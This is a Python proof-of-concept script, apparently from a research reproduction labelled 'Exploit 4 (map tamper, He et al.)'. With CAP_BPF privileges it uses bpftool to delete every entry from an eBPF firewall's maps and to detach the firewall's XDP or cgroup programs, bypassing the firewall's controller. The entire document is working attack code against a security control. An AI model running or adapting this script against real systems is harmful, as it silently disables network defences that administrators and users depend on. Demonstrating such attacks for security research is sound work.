"""Exploit 4 (map tamper, He et al.): what a process holding CAP_BPF can do to the
firewall without touching its controller. Works on any build: keys are read back
from the map itself, so the key layout does not need to be known.

  flush  <map-name>        delete every entry of a map; prints how many
  detach <xdp|cgroup>      detach our links of that kind; prints how many
"""

import json
import subprocess
import sys


def bpftool(*args):
    out = subprocess.run(["bpftool", "-j", *args], capture_output=True, text=True, check=True).stdout
    return json.loads(out) if out.strip() else []


def flush(name):
    n = 0
    for entry in bpftool("map", "dump", "name", name):
        key = [b.replace("0x", "") for b in entry["key"]]
        subprocess.run(["bpftool", "map", "delete", "name", name, "key", "hex", *key], check=True)
        n += 1
    return n


def detach(kind):
    n = 0
    for link in bpftool("link", "show"):
        prog = bpftool("prog", "show", "id", str(link["prog_id"]))
        if link.get("type") == kind and prog.get("name", "").startswith("fw_"):
            subprocess.run(["bpftool", "link", "detach", "id", str(link["id"])], check=True)
            n += 1
    return n


if __name__ == "__main__":
    cmd, arg = sys.argv[1], sys.argv[2]
    print(flush(arg) if cmd == "flush" else detach(arg))
